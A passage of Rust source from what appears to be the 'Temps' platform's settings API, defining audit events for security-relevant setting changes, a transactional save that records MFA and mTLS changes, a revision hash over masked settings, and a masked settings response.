// SPDX-FileCopyrightText: 2024-2026 Temps Contributors
// SPDX-License-Identifier: MIT OR Apache-2.0

use crate::deployment_access_default::DefaultAccessChange;
use crate::second_factor_rules::{
    audit_second_factor_rules, no_administrator_with_mfa, refuse_mfa_rule_by_someone_without_mfa,
    SecondFactorRules,
};
use axum::{
    extract::{Extension, State},
    http::{header, StatusCode},
    response::IntoResponse,
    routing::{delete, get, post, put},
    Json, Router,
};
use rand::RngExt;
use serde::{Deserialize, Serialize};
use std::sync::Arc;
use temps_auth::{permission_guard, RequireAuth};
use temps_config::disk_status::DiskSpaceCheckResult;
use temps_config::preserve_provider_credential_proof;
use temps_config::AiChatLimitsSettings;
use temps_config::AiConfigSettings;
use temps_config::AiWorkspaceFileLimitsSettings;
use temps_config::AppSettings;
use temps_config::BuildLimitsSettings;
use temps_config::CloudSettings;
use temps_config::ClusterDnsSettings;
use temps_config::ContainerLogSettings;
use temps_config::DiskSpaceAlertSettings;
use temps_config::ImageRetentionSettings;
use temps_config::LetsEncryptSettings;
use temps_config::MetricsStoreKind;
use temps_config::MonitoringSettings;
use temps_config::ObservabilityCompressionSettings;
use temps_config::OnDemandTlsSettings;
use temps_config::RateLimitSettings;
use temps_config::RequestTimeoutSettings;
use temps_config::ScreenshotSettings;
use temps_config::SecurityHeadersSettings;
use temps_config::UnroutedHostSettings;
use temps_config::MAX_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR;
use temps_config::MIN_CLOUD_TELEMETRY_BULK_ANOMALY_FACTOR;
use temps_config::{
    ConfigService, EffectiveTelemetryPolicies, TrustedPrivateNetworksIntent,
    TrustedProxyRangesIntent,
};
use temps_core::crypto::sha256_hex;
use temps_core::detached_write::run_to_completion;
use temps_core::error_builder::ErrorBuilder;
use temps_core::{
    problemdetails::Problem, AuditContext, AuditLogger, AuditOperation, ClickHouseCompression,
    ObservabilityRetentionSettings, PublicHostnameStrategy, RequestMetadata,
};
use temps_entities::project_deployment_api_access::DeploymentApiAccess;
use tracing::{error, info, warn};
use utoipa::{OpenApi, ToSchema};

use crate::enrollment_audit::{EnrollmentTokenMintedAudit, EnrollmentTokenRevokedAudit};

pub struct SettingsState {
    pub config_service: Arc<ConfigService>,
    pub encryption_service: Arc<temps_core::EncryptionService>,
    pub audit_service: Arc<dyn AuditLogger>,
    /// The audit writer itself, for the record of a security settings change:
    /// only the writer can write it inside the settings transaction.
    pub security_audit_service: Arc<temps_audit::AuditService>,
    pub sensitive_action_authorizer: Arc<dyn temps_core::SensitiveActionAuthorizer>,
    pub route_table_refresher: Option<Arc<dyn temps_core::route_table::RouteTableRefresher>>,
    /// Node enrollment token minting/listing/revocation (ADR-020 WS-1.1).
    pub enrollment_token_service: Arc<temps_config::enrollment_tokens::EnrollmentTokenService>,
    /// Result slot of the background release-update notifier (`temps serve`
    /// writes it). `None` in host processes that don't run the notifier
    /// (e.g. the standalone proxy's plugin context) — the update-status
    /// endpoint then reports "no update known".
    pub update_status: Option<Arc<temps_core::UpdateStatusSlot>>,
    /// Applies a release and restarts the server. `None` in hosts that cannot
    /// meaningfully restart themselves (e.g. the standalone proxy) — the
    /// update endpoints then report the feature as unsupported here rather
    /// than pretending it is merely misconfigured.
    pub self_updater: Option<ConsoleSelfUpdater>,
    /// Last result of the background ClickHouse preflight probe. `None` when
    /// ClickHouse is not configured on this instance.
    pub clickhouse_health: Option<Arc<temps_clickhouse::ClickHouseHealth>>,
}

/// The updater of a process that owns the Temps binary, with that machine's
/// host policy (ADR-135). The two come together: a process that can replace
/// its binary has loaded a host policy file at startup, and the handler
/// checks it before asking the updater to start.
#[derive(Clone)]
pub struct ConsoleSelfUpdater {
    pub updater: Arc<dyn temps_core::SelfUpdater>,
    pub host_policy: temps_host_policy::LocalHostPolicy,
}

#[derive(Debug, Clone, serde::Serialize)]
struct SettingsUpdatedAudit {
    context: AuditContext,
}

#[derive(Debug, Clone, serde::Serialize)]
struct ClusterCaRotatedAudit {
    context: AuditContext,
    previous_fingerprint: String,
    new_fingerprint: String,
    revoked_enrollment_tokens: u64,
}

impl AuditOperation for ClusterCaRotatedAudit {
    fn operation_type(&self) -> String {
        "CLUSTER_CA_ROTATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

impl AuditOperation for SettingsUpdatedAudit {
    fn operation_type(&self) -> String {
        "SETTINGS_UPDATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// The two ADR-042 §6.3 bulk-activation guard settings, resolved to the values
/// that would actually be **in effect**.
///
/// Effective rather than raw, for both of the jobs this type has. The
/// permission bar must compare like with like — `None` and `Some(5.0)` are the
/// same guard, and treating a client that omits the field as "widening from
/// nothing" would refuse ordinary saves. And the audit record has to name the
/// number that was really in force, because the point of writing it down is that
/// somebody months later can say what this instance's spend guard was on a given
/// day without also having to know which build's defaults applied.
#[derive(Debug, Clone, Copy, PartialEq)]
struct BulkActivationGuards {
    anomaly_factor: f32,
    rate_limit_spans_per_sec: Option<u32>,
}

impl From<&CloudSettings> for BulkActivationGuards {
    fn from(cloud: &CloudSettings) -> Self {
        Self {
            anomaly_factor: cloud.effective_bulk_anomaly_factor(),
            rate_limit_spans_per_sec: cloud.effective_bulk_rate_limit_spans_per_sec(),
        }
    }
}

/// `CLOUD_TELEMETRY_BULK_GUARD_UPDATED` — a change to one of ADR-042 §6.3's two
/// bulk-activation guard settings, carrying the values on both sides.
///
/// A separate event from `SETTINGS_UPDATED`, which records only who saved and
/// from where. That is enough for a presentation setting and not nearly enough
/// for these two: widening the anomaly factor from 5× to 50× raises the ceiling
/// on what a purchase-triggered activation may spend without any human
/// confirming it, and under one undifferentiated `SETTINGS_UPDATED` row it is
/// indistinguishable from somebody changing the instance's display name. An
/// audit trail that cannot answer "when did this instance's spend guard change,
/// and to what" is not an audit trail for a money guard.
#[derive(Debug, Clone, serde::Serialize)]
struct CloudTelemetryBulkGuardUpdatedAudit {
    context: AuditContext,
    previous_anomaly_factor: f32,
    new_anomaly_factor: f32,
    previous_rate_limit_spans_per_sec: Option<u32>,
    new_rate_limit_spans_per_sec: Option<u32>,
    /// Whether this change *loosened* the money guard — i.e. raised the anomaly
    /// factor. Recorded as its own field so the one direction that matters is
    /// greppable without a reader having to compare two floats themselves.
    widened_anomaly_factor: bool,
}

impl AuditOperation for CloudTelemetryBulkGuardUpdatedAudit {
    fn operation_type(&self) -> String {
        "CLOUD_TELEMETRY_BULK_GUARD_UPDATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// `PUBLIC_INGRESS_URL_UPDATED` — a change to the base URL handed to third
/// parties that call back into Temps (ADR-051).
///
/// A separate event from `SETTINGS_UPDATED` because it redirects where every
/// provider webhook, tracking link and DSN points: an audit trail has to be
/// able to answer "when did callbacks start going to this host, and who moved
/// them" without diffing two settings documents.
#[derive(Debug, Clone, serde::Serialize)]
struct PublicIngressUrlUpdatedAudit {
    context: AuditContext,
    previous_url: Option<String>,
    new_url: Option<String>,
}

impl AuditOperation for PublicIngressUrlUpdatedAudit {
    fn operation_type(&self) -> String {
        "PUBLIC_INGRESS_URL_UPDATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// Record the old and new instance-wide response privacy choices.
#[derive(Debug, Clone, serde::Serialize)]
struct PlatformIdentityExposureUpdatedAudit {
    context: AuditContext,
    previous_enabled: bool,
    new_enabled: bool,
}

impl AuditOperation for PlatformIdentityExposureUpdatedAudit {
    fn operation_type(&self) -> String {
        "PLATFORM_IDENTITY_EXPOSURE_UPDATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// `UNROUTED_HOSTS_UPDATED`: which names under the application domain may
/// reach the console and API changed, with both sides.
#[derive(Debug, Clone, serde::Serialize)]
struct UnroutedHostsUpdatedAudit {
    context: AuditContext,
    previous: UnroutedHostSettings,
    new: UnroutedHostSettings,
}

impl AuditOperation for UnroutedHostsUpdatedAudit {
    fn operation_type(&self) -> String {
        "UNROUTED_HOSTS_UPDATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// `FORWARDED_IP_TRUST_UPDATED` — a change to whether Temps trusts
/// `X-Forwarded-For`/`X-Real-IP` from a loopback reverse proxy.
///
/// A separate event from `SETTINGS_UPDATED`, for the same reason as the bulk
/// activation guard above: this toggle decides which IP address feeds
/// analytics, proxy logs, and IP-based access-control decisions, so it must
/// be distinguishable in the audit trail from an unrelated settings save.
#[derive(Debug, Clone, serde::Serialize)]
struct ForwardedIpTrustUpdatedAudit {
    context: AuditContext,
    previous_enabled: bool,
    new_enabled: bool,
    previous_cidrs: Vec<String>,
    new_cidrs: Vec<String>,
}

impl AuditOperation for ForwardedIpTrustUpdatedAudit {
    fn operation_type(&self) -> String {
        "FORWARDED_IP_TRUST_UPDATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// `CLICKHOUSE_COMPRESSION_UPDATED` — the wire compression Temps uses to talk
/// to ClickHouse changed.
///
/// A separate event from `SETTINGS_UPDATED` because the wrong mode makes every
/// ClickHouse-backed feature (analytics, traces, proxy logs, metrics) return
/// nothing once the process restarts, and the trail must say who chose it and
/// what it replaced.
#[derive(Debug, Clone, serde::Serialize)]
struct ClickHouseCompressionUpdatedAudit {
    context: AuditContext,
    previous_compression: ClickHouseCompression,
    new_compression: ClickHouseCompression,
}

impl AuditOperation for ClickHouseCompressionUpdatedAudit {
    fn operation_type(&self) -> String {
        "CLICKHOUSE_COMPRESSION_UPDATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// `TRUSTED_PRIVATE_NETWORKS_UPDATED` — the private networks user-configured
/// outbound requests may reach changed.
///
/// A separate event from `SETTINGS_UPDATED` because this list widens the SSRF
/// guard: every project member who can create a webhook, uptime check, or AI
/// provider can reach addresses inside it. Both sides are recorded so the
/// audit trail answers "who opened this network, and when".
#[derive(Debug, Clone, serde::Serialize)]
struct TrustedPrivateNetworksUpdatedAudit {
    context: AuditContext,
    previous_networks: Vec<String>,
    new_networks: Vec<String>,
}

impl AuditOperation for TrustedPrivateNetworksUpdatedAudit {
    fn operation_type(&self) -> String {
        "TRUSTED_PRIVATE_NETWORKS_UPDATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// `GEO_LICENSE_KEY_UPDATED` — the MaxMind license key was stored, rotated,
/// or removed.
///
/// A separate event from `SETTINGS_UPDATED` for the same reason as the two
/// above: this is a credential write. Storing or clearing it changes which
/// third party this instance authenticates to and downloads geolocation data
/// from, and under one undifferentiated `SETTINGS_UPDATED` row "somebody
/// replaced the MaxMind credential" is indistinguishable from "somebody
/// changed the refresh interval".
///
/// Booleans only. Neither the key nor its ciphertext is recorded — an audit
/// trail is a long-lived, widely-readable store, and "a key was set" is the
/// entire security-relevant fact.
#[derive(Debug, Clone, serde::Serialize)]
struct GeoLicenseKeyUpdatedAudit {
    context: AuditContext,
    /// A new key was submitted and encrypted (first save or a rotation).
    key_set: bool,
    /// The stored key was removed, reverting downloads to the bundled copy.
    key_cleared: bool,
}

impl AuditOperation for GeoLicenseKeyUpdatedAudit {
    fn operation_type(&self) -> String {
        "GEO_LICENSE_KEY_UPDATED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// One security setting's value before and after a save.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize)]
struct SecuritySettingChange {
    from: bool,
    to: bool,
}

/// `SECURITY_SETTINGS_UPDATED` — a setting that decides how accounts and
/// worker nodes prove who they are changed: whether administrators must use
/// a second factor, whether nodes must present a client certificate, and
/// whether the shared enrollment token is still accepted.
///
/// A separate event from `SETTINGS_UPDATED`, which carries no field values:
/// under that row alone, turning one of these off cannot be told apart from
/// an unrelated save. Keyed by setting name, with both sides. The security
/// notifications announce this event to the instance's administrators.
#[derive(Debug, Clone, serde::Serialize)]
struct SecuritySettingsUpdatedAudit {
    context: AuditContext,
    changes: std::collections::BTreeMap<&'static str, SecuritySettingChange>,
}

impl AuditOperation for SecuritySettingsUpdatedAudit {
    fn operation_type(&self) -> String {
        temps_core::security_events::SECURITY_SETTINGS_OPERATION.to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// Save the settings, writing the `SECURITY_SETTINGS_UPDATED` record of a
/// changed security setting through the same transaction: the change and its
/// record are committed together or not at all. The record is offered to the
/// notifier once both are.
///
/// Runs on a task of its own, so a client that disconnects after the commit
/// does not take the notification with it. The outer error is that task not
/// finishing.
#[allow(
    clippy::too_many_arguments,
    reason = "forwards what `update_settings_checked` takes, with who made the change"
)]
async fn save_settings_recording_security_changes(
    app_state: &SettingsState,
    settings: AppSettings,
    geo_license_key_intent: temps_config::GeoLicenseKeyIntent,
    trusted_private_networks_intent: TrustedPrivateNetworksIntent,
    proxy_intent: TrustedProxyRangesIntent,
    revision_check: temps_config::SettingsRevisionCheck,
    context: AuditContext,
    clearance: temps_core::Clearance,
) -> Result<Result<temps_config::SettingsUpdateResult, temps_config::ConfigServiceError>, Problem> {
    let config_service = app_state.config_service.clone();
    let audit_service = app_state.security_audit_service.clone();
    tokio::spawn(async move {
        let user_id = context.user_id;
        // Before the transaction opens: it reads the connection pool.
        let origin = audit_service
            .resolve_origin(
                temps_core::security_events::SECURITY_SETTINGS_OPERATION,
                context.ip_address.clone(),
            )
            .await;
        let stored = Arc::new(std::sync::Mutex::new(None));
        let recorder: temps_config::SecuritySettingsRecorder = {
            let audit_service = audit_service.clone();
            let stored = stored.clone();
            Box::new(move |previous, next, txn| {
                Box::pin(async move {
                    let audit = SecuritySettingsUpdatedAudit {
                        context,
                        changes: security_setting_changes(previous, next),
                    };
                    let row = audit_service.insert_audit_log(origin, &audit, txn).await?;
                    *stored
                        .lock()
                        .unwrap_or_else(std::sync::PoisonError::into_inner) = Some(row);
                    Ok(())
                })
            })
        };
        let saved = config_service
            .update_settings_checked(
                settings,
                geo_license_key_intent,
                trusted_private_networks_intent,
                proxy_intent,
                Some(revision_check),
                Some(recorder),
                &clearance,
            )
            .await?;
        let recorded = stored
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
            .take();
        if let Some(row) = recorded {
            audit_service.publish(row);
            info!(
                user_id,
                changes = ?security_setting_changes(saved.previous_security, saved.security),
                "Security settings changed"
            );
        }
        Ok(saved)
    })
    .await
    .map_err(|join_error| {
        error!(error = %join_error, "settings save did not complete");
        ErrorBuilder::new(StatusCode::INTERNAL_SERVER_ERROR)
            .type_("https://temps.sh/probs/settings-error")
            .title("Settings Error")
            .detail("The settings save did not complete. Reload the settings to see their state.")
            .build()
    })
}

/// The security settings whose value differs between `previous` and `next`.
fn security_setting_changes(
    previous: temps_config::SecuritySettingValues,
    next: temps_config::SecuritySettingValues,
) -> std::collections::BTreeMap<&'static str, SecuritySettingChange> {
    [
        (
            "require_mfa_for_admins",
            previous.require_mfa_for_admins,
            next.require_mfa_for_admins,
        ),
        (
            "require_mfa_for_all_users",
            previous.require_mfa_for_all_users,
            next.require_mfa_for_all_users,
        ),
        (
            "require_mfa_for_sensitive_actions",
            previous.require_mfa_for_sensitive_actions,
            next.require_mfa_for_sensitive_actions,
        ),
        (
            "second_factor_awaits_administrator",
            previous.second_factor_awaits_administrator,
            next.second_factor_awaits_administrator,
        ),
        (
            "multi_node.require_mtls",
            previous.require_mtls,
            next.require_mtls,
        ),
        (
            "multi_node.legacy_shared_token_enabled",
            previous.legacy_shared_token_enabled,
            next.legacy_shared_token_enabled,
        ),
    ]
    .into_iter()
    .filter(|(_, from, to)| from != to)
    .map(|(setting, from, to)| (setting, SecuritySettingChange { from, to }))
    .collect()
}

/// Audit record for a console-triggered platform update. Written before the
/// process exits, so the trail survives the restart it causes.
#[derive(Debug, Clone, serde::Serialize)]
struct PlatformUpdateStartedAudit {
    context: AuditContext,
    /// Version the server was running when the update was requested.
    from_version: String,
    /// Explicitly pinned target, or `None` for "newest on this channel".
    target_version: Option<String>,
}

impl AuditOperation for PlatformUpdateStartedAudit {
    fn operation_type(&self) -> String {
        "PLATFORM_UPDATE_STARTED".to_string()
    }
    fn user_id(&self) -> Option<i32> {
        Some(self.context.user_id)
    }
    fn ip_address(&self) -> Option<String> {
        self.context.ip_address.clone()
    }
    fn user_agent(&self) -> &str {
        &self.context.user_agent
    }
    fn serialize(&self) -> temps_core::AuditResult<String> {
        temps_core::serialize_audit_operation(self)
    }
}

/// Response for successful settings update
#[derive(Debug, Serialize, Deserialize, ToSchema)]
pub struct SettingsUpdateResponse {
    pub message: String,
    /// `PUT /settings`: revision of the saved settings, to send as
    /// `expected_revision` with the next save.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub revision: Option<String>,
}

/// `PUT /settings` body: the settings document (partial documents keep the
/// omitted fields), plus the revision it was read with.
///
/// Schema only: the handler reads the raw body, because which fields were
/// sent is information deserialization destroys.
#[derive(Debug, Deserialize, ToSchema)]
#[allow(
    dead_code,
    reason = "documents the body for OpenAPI; the handler reads the raw JSON"
)]
pub struct UpdateSettingsRequest {
    #[serde(flatten)]
    pub settings: AppSettings,
    /// The `revision` from `GET /settings`. When set and the settings have
    /// changed since, the save is refused with 409 and nothing changes.
    /// When omitted the save is unconditional (older clients).
    #[serde(default)]
    pub expected_revision: Option<String>,
}

/// Keys of the masked settings view a `PUT /settings` never writes: they
/// have dedicated writers (or are recorded by a background job), and the
/// generic save keeps their stored values, so a change to them cannot be
/// lost and must not make an open settings form stale.
const REVISION_EXCLUDED_KEYS: [&str; 3] = [
    "revision",
    "plugin_installation_reporting_enabled",
    "preview_gateway",
];
/// The geo refresh job's recorded state, kept from the stored row by every
/// generic save (`GeoSettings::preserve_recorded_state`).
const REVISION_EXCLUDED_GEO_KEYS: [&str; 5] = [
    "last_refreshed_at",
    "source",
    "last_check_at",
    "last_check_status",
    "last_error",
];

/// Settings a `PUT /settings` writes that the masked view leaves out. None
/// is a credential, so they are added to the revision as stored.
const REVISION_WRITABLE_OUTSIDE_THE_VIEW: [&str; 3] = [
    "environment_hostname_template",
    "production_hostname_template",
    "control_plane_resources",
];

/// Revision of the platform settings (#2081), over the masked view a reader
/// sees, never the stored secrets: a hash of a stored credential would let
/// anyone who can read the settings guess it offline. Every other setting a
/// save writes is covered too ([`REVISION_WRITABLE_OUTSIDE_THE_VIEW`]); a
/// change to a credential alone does not change it, which the service's merge
/// base check covers instead.
pub(crate) fn settings_revision(settings: &AppSettings) -> String {
    let mut view = serde_json::to_value(AppSettingsResponse::from(settings.clone()))
        // Serializing a plain struct does not fail; if it ever did, every
        // revision would be the same and saves would be unconditional, as
        // they were before revisions existed.
        .unwrap_or_default();
    let stored = serde_json::to_value(settings).unwrap_or_default();
    if let Some(view) = view.as_object_mut() {
        for key in REVISION_EXCLUDED_KEYS {
            view.remove(key);
        }
        for key in REVISION_WRITABLE_OUTSIDE_THE_VIEW {
            if let Some(value) = stored.get(key) {
                view.insert(key.to_string(), value.clone());
            }
        }
        if let Some(geo) = view.get_mut("geo").and_then(|geo| geo.as_object_mut()) {
            for key in REVISION_EXCLUDED_GEO_KEYS {
                geo.remove(key);
            }
        }
    }
    temps_core::revision::document_revision(&view)
}

/// Response returned when a join token is generated (plaintext shown once)
#[derive(Debug, Serialize, Deserialize, ToSchema)]
pub struct GenerateJoinTokenResponse {
    /// The plaintext join token — shown only once, save it now
    pub token: String,
    pub message: String,
}

/// Response for join token status check
#[derive(Debug, Serialize, Deserialize, ToSchema)]
pub struct JoinTokenStatusResponse {
    /// Whether a join token has been configured
    pub has_token: bool,
}

/// Safe response for application settings that masks sensitive fields
#[derive(Debug, Clone, Serialize, Deserialize, ToSchema)]
pub struct AppSettingsResponse {
    /// Consent for verified external-plugin installation count reporting.
    pub plugin_installation_reporting_enabled: bool,
    // Core settings
    pub external_url: Option<String>,
    pub internal_url: Option<String>,
    /// Base URL handed to third parties that call back into Temps (ADR-051).
    /// `None` means callbacks use `external_url`; see
    /// `GET /settings/public-ingress` for the effective value.
    pub public_ingress_url: Option<String>,
    pub preview_domain: String,
    /// What a hostname under `preview_domain` that no application uses
    /// answers, and the hostnames that still reach Temps.
    pub unrouted_hosts: UnroutedHostSettings,
    /// Public edge target that synced DNS records point at (IP → A/AAAA, else CNAME).
    pub edge_target: Option<String>,
    /// Applies Cloudflare delivery only to future projects.
    pub cloudflare_new_projects: bool,
    pub bunny_new_projects: bool,
    /// Whether plain-HTTP requests to the console host are redirected to HTTPS.
    /// `None` inherits the per-host certificate heuristic; `Some(b)` is an
    /// explicit operator override. No sensitive content.
    pub console_force_https: Option<bool>,
    /// Port the main Pingora proxy listens on (parsed from `--address`), the
    /// same value `ConfigService::proxy_port()` feeds into
    /// `compute_deployment_url`/`compute_environment_url` when `external_url`
    /// is unset. The console uses this to preview a project's real
    /// `{slug}-{env_slug}.{preview_domain}:{port}` URL before it's deployed.
    pub proxy_port: u16,

    /// Managed control-plane destination and explicit export consent flags.
    pub cloud: CloudSettings,

    // Screenshot settings
    pub screenshots: ScreenshotSettings,

    // TLS/ACME settings
    pub letsencrypt: LetsEncryptSettings,

    // DNS provider settings with masked API key
    pub dns_provider: DnsProviderSettingsMasked,

    // Security settings
    pub security_headers: SecurityHeadersSettings,
    pub rate_limiting: RateLimitSettings,
    /// Database-backed opt-in; this is the sole control surface for every
    /// proxy process, including a standalone `temps proxy`.
    pub trust_loopback_forwarded_ip: bool,
    /// Inbound proxy IP addresses/CIDRs trusted for forwarded client IP headers.
    pub trusted_proxy_cidrs: Vec<String>,
    /// Opt in to proxy-added platform branding in public application responses.
    pub expose_platform_identity: bool,
    /// The header a trusted loopback proxy sends the visitor's JA4 in.
    /// `None` records no JA4 behind such a proxy.
    #[schema(example = "x-ja4")]
    pub loopback_ja4_header: Option<String>,

    // Docker registry settings with masked password
    pub docker_registry: DockerRegistrySettingsMasked,

    /// Prefix applied to implicit Docker Hub base images in generated
    /// Dockerfiles (e.g. autopack's `FROM node:22-slim`). No sensitive
    /// content, passed through as-is. `None`/empty disables rewriting.
    pub registry_mirror_prefix: Option<String>,

    // Monitoring settings
    pub disk_space_alert: DiskSpaceAlertSettings,

    // Docker container log rotation settings
    pub container_logs: ContainerLogSettings,

    // Agent sandbox settings with masked per-provider credentials
    pub agent_sandbox: AgentSandboxSettingsMasked,

    // AI config (config repo for skills/MCP/etc)
    pub ai_config: AiConfigSettings,

    // Workspace preview gateway (shared_secret masked)
    pub preview_gateway: PreviewGatewaySettingsMasked,

    // Multi-node cluster settings (join_token_hash elided)
    pub multi_node: MultiNodeSettingsMasked,

    // Metrics monitoring settings (clickhouse_url masked)
    pub monitoring: MonitoringSettingsMasked,

    /// Number of enabled, running services the MetricsScraper currently
    /// includes. Used for the lightweight storage estimate in the UI.
    pub monitored_services_count: Option<u64>,

    /// TimescaleDB compression delays for immutable proxy logs and OTel spans.
    pub observability_compression: ObservabilityCompressionSettings,

    /// Retention windows for raw proxy logs and OpenTelemetry data.
    pub observability_retention: ObservabilityRetentionSettings,

    /// Retention of analytics events and of the visitors and client IP
    /// addresses attached to them.
    pub analytics_retention: temps_config::AnalyticsRetentionSettings,

    /// ClickHouse wire compression: the stored choice, the mode the running
    /// process actually uses, and what the startup probe found. Always
    /// present; `configured: false` explains what is missing instead of the
    /// section disappearing.
    pub clickhouse: ClickHouseSettingsResponse,

    /// Geolocation refresh policy and freshness, with the MaxMind license key
    /// reported only as a boolean.
    pub geo: GeoSettingsMasked,

    /// OTLP ingest limits, background jobs and S3 log archival. The archive
    /// credentials are reported only as booleans.
    pub otel_ingest: OtelIngestSettingsMasked,

    /// Backup executor concurrency. No sensitive content.
    pub backup_executor: temps_config::BackupExecutorSettings,

    /// Caps of the durable error-event spool. No sensitive content.
    pub error_ingest: temps_config::ErrorIngestSettings,

    /// The storage backend the runtime is **actually** using for metrics,
    /// after reconciling the `monitoring.store` toggle with the server's
    /// `TEMPS_CLICKHOUSE_*` configuration. When `monitoring.store` is
    /// `click_house` but those env vars are not fully set, the runtime falls
    /// back to TimescaleDB — in that case this reports `timescale_db` even
    /// though `monitoring.store` says `click_house`. The UI shows this as the
    /// effective backend and warns when it diverges from the configured store.
    pub effective_metrics_store: MetricsStoreKind,

    /// Storage backend actually used for proxy logs, OTel spans, and OTel
    /// metrics. OTel logs remain TimescaleDB-backed. Unlike resource metrics,
    /// these domains switch to ClickHouse whenever the server-level ClickHouse
    /// connection is configured; they do not use the monitoring store toggle.
    pub effective_observability_store: MetricsStoreKind,

    // Outbound TLS verification toggle
    pub insecure_tls: bool,

    /// Private networks (normalized CIDRs) that user-configured outbound
    /// requests may reach despite the SSRF guard. Empty means none.
    pub trusted_private_networks: Vec<String>,

    /// Whether `temps setup` has been run at least once. The web onboarding
    /// wizard checks this field on load and skips itself when true.
    pub setup_complete: bool,

    /// When enabled, Admin-role accounts without MFA enrolled are rejected
    /// at password login (bherila/temps#32), and must enrol before an
    /// SSO/OIDC sign-in issues them a session.
    pub require_mfa_for_admins: bool,

    /// When enabled, everybody needs a second factor to sign in. Whoever has
    /// none sets it up while signing in; with `require_mfa_for_admins` on too,
    /// an administrator can do that only through single sign-on. Sessions that began without one
    /// stop working. API keys and existing CLI logins are not affected; a new
    /// one approved in the browser needs one too.
    pub require_mfa_for_all_users: bool,

    /// What the deployments of a new project may do in the Temps API until
    /// the project chooses for itself.
    pub default_deployment_api_access: DeploymentApiAccess,
    /// How long a console session lasts after sign-in, in hours (1 to 2160,
    /// default 168). Applies to sessions issued after a change.
    pub session_lifetime_hours: u32,

    /// Minutes a console session may go unused before it ends (5 to 10080),
    /// or null for no limit. Applies to existing sessions at once. Use is
    /// recorded every 30 seconds, and what a page loads within a minute of
    /// the last input counts, so a session can end up to two minutes late.
    #[schema(minimum = 5, maximum = 10080)]
    pub session_idle_minutes: Option<u32>,

    /// When enabled, sensitive actions need a second factor from everybody:
    /// a user without one sets it up first, and API keys and CLI tokens
    /// cannot do the ones that hand out access, except that an API key can
    /// still rotate itself.
    pub require_mfa_for_sensitive_actions: bool,

    /// While true, `require_mfa_for_sensitive_actions` turns on by itself once
    /// an administrator has a second factor. A new installation starts with
    /// this. Save false before that to keep the rule off; true does not start
    /// it again.
    pub second_factor_awaits_administrator: bool,

    /// On-demand (lazy) HTTP-01 TLS issuance (ADR-018). No sensitive content,
    /// passed through as-is so operators can see whether on-demand
    /// certificates are enabled and for which zone.
    pub on_demand_tls: OnDemandTlsSettings,

    /// Cluster-DNS resolver settings (ADR-024, experimental beta). No masking
    /// needed — `enabled` is a plain bool with no sensitive content. Passed
    /// through as-is so the settings UI can read and toggle the flag.
    pub cluster_dns: ClusterDnsSettings,

    /// Build-time resource limits (control-plane only). No sensitive content,
    /// passed through as-is.
    pub build_limits: BuildLimitsSettings,

    /// Per-turn limits for the AI chat. No sensitive content.
    pub ai_chat_limits: AiChatLimitsSettings,
    /// Persistent AI workspace file transfer and preview limits.
    pub ai_workspace_file_limits: AiWorkspaceFileLimitsSettings,
